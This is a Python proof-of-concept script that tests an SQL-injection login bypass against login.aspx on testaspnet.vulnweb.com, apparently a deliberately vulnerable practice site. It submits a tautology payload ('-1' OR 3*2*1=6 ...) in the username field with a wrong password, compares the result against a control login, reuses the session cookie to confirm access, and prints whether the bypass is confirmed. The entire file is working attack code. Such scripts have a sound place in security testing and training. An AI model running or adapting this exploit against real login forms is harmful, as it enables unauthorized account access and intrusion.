#!/usr/bin/env python3
"""Confirm the login.aspx authentication bypass and that the session persists."""
import re

import requests
from requests.packages.urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

BASE = "http://testaspnet.vulnweb.com"
LOGIN = BASE + "/login.aspx"
PAYLOAD = "-1' OR 3*2*1=6 AND 000725=000725 -- "


def fields(html):
    hidden, buttons = {}, []
    for m in re.finditer(r"<input\b[^>]*>", html, re.I):
        tag = m.group(0)
        n = re.search(r'name="([^"]*)"', tag, re.I)
        v = re.search(r'value="([^"]*)"', tag, re.I)
        t = re.search(r'type="([^"]*)"', tag, re.I)
        if not n:
            continue
        kind = (t.group(1) if t else "text").lower()
        if kind == "hidden":
            hidden[n.group(1)] = v.group(1) if v else ""
        elif kind == "submit":
            buttons.append((n.group(1), v.group(1) if v else "Login"))
    return hidden, buttons


def is_logged_in(html):
    return ("name=\"tbUsername\"" not in html) and ("tbPassword" not in html)


def attempt(user):
    s = requests.Session()
    s.headers["User-Agent"] = "Mozilla/5.0 (authcheck/1.0)"
    page = s.get(LOGIN, timeout=30)
    hidden, buttons = fields(page.text)
    data = dict(hidden)
    data["tbUsername"] = user
    data["tbPassword"] = "wrong-password-on-purpose"
    for name, value in buttons:
        data[name] = value
    r = s.post(LOGIN, data=data, timeout=30, allow_redirects=True)
    text = re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", r.text)).strip()
    print("\n  user=%-40s bytes=%d logged_in=%s" % (user[:40], len(r.content), is_logged_in(r.text)))
    print("  cookies=%s" % "; ".join(c.name for c in s.cookies))
    print("  text: %s" % text[:170])
    return s, is_logged_in(r.text)


print("CONTROL: unknown user, wrong password")
s1, ok1 = attempt("no-such-user@example.com")

print("\nTEST: SQL tautology in tbUsername, wrong password")
s2, ok2 = attempt(PAYLOAD)

print("\nSESSION REUSE (same cookie jar)")
r = s2.get(BASE + "/default.aspx", timeout=30)
text = re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", r.text)).strip()
print("  GET /default.aspx -> %d bytes, logged_in=%s" % (len(r.content), is_logged_in(r.text)))
print("  text: %s" % text[:170])

anon = requests.Session().get(BASE + "/default.aspx", timeout=30)
print("  anon /default.aspx -> %d bytes, logged_in=%s"
      % (len(anon.content), is_logged_in(anon.text)))

print("\nRESULT")
print("  control_logged_in = %s" % ok1)
print("  bypass_logged_in  = %s" % ok2)
print("  session_persisted = %s" % is_logged_in(r.text))
print("  anon_logged_in    = %s" % is_logged_in(anon.text))
if ok2 and not ok1 and is_logged_in(r.text) and not is_logged_in(anon.text):
    print("  => AUTHENTICATION BYPASS CONFIRMED")
else:
    print("  => not confirmed by this check")
